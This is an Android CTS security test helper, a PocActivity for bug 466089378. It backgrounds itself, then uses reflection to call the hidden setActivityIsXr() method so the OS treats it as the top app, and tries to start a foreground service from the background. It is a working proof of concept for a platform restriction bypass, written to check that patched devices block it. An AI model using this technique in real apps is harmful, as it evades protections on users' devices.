/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.BUG_466089378_helper;

import android.app.Activity;
import android.app.ForegroundServiceStartNotAllowedException;
import android.content.ContentResolver;
import android.content.Intent;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.lang.reflect.Method;

public class PocActivity extends Activity {

    @Override
    protected void onResume() {
        try {
            super.onResume();

            // Send the activity to the background dynamically.
            moveTaskToBack(true);
        } catch (Exception e) {
            Log.e(
                    "bug_466089378_error",
                    "Exception occurred in 'onResume()' of 'PocActivity': " + e.getMessage());
        }
    }

    @Override
    protected void onStop() {
        try {
            super.onStop();

            // Wait for 20 seconds to ensure the 'helper-app' is completely in background.
            new Handler(Looper.getMainLooper())
                    .postDelayed(() -> attemptToLaunchForegroundService(), /* timeout= */ 20_000L);
        } catch (Exception e) {
            Log.e(
                    "bug_466089378_error",
                    "Exception occurred in 'onStop()' of 'PocActivity': " + e.getMessage());
        }
    }

    // Helper method to launch 'PocService' as a foreground service.
    private void attemptToLaunchForegroundService() {
        try {
            // Invoke the vulnerable method 'setActivityIsXr()' to trick the OS into thinking
            // 'helper-app' as the top app, from the background.
            final Method setActivityIsXr = getMethod(Activity.class, "setActivityIsXr");
            setActivityIsXr.invoke(this);

            // Trigger a content provider transaction to force the Activity Manager to immediately
            // refresh its process state records, tricking the OS into evaluating the 'helper-app'
            // as active/visible before launching the foreground service.
            final ContentResolver resolver = getContentResolver();
            resolver.call(
                    Uri.parse("content://android.security.cts.BUG_466089378_helper.provider"),
                    /* method= */ "bug_466089378_dummy_method",
                    /* arg= */ null,
                    /* extras= */ null);
            try {
                // Start 'PocService' as a foreground service.
                startForegroundService(new Intent(PocActivity.this, PocService.class));
            } catch (ForegroundServiceStartNotAllowedException e) {
                // System correctly blocked foreground service launch from background on
                // patched devices.
                Log.e(
                        "bug_466089378_error",
                        "Exception occurred while attempting to launch foreground service: "
                                + e.getMessage());
            }
            sendBroadcast(
                    new Intent("bug_466089378_broadcast_action")
                            .putExtra("postDelayExecuted", true));
        } catch (Exception e) {
            Log.e(
                    "bug_466089378_error",
                    "Exception occurred in 'attemptToLaunchForegroundService()' of 'PocActivity': "
                            + e.getMessage());
        }
    }

    // Helper method to fetch a method from a class via reflection.
    private Method getMethod(Class clazz, String methodName) throws Exception {
        for (Method method : clazz.getDeclaredMethods()) {
            if (methodName.equals(method.getName())) {
                method.setAccessible(true);
                return method;
            }
        }

        // Throw an exception if the method was not found.
        throw new Exception(
                String.format(
                        "Unable to get method '%s' in class '%s'.", methodName, clazz.getName()));
    }
}
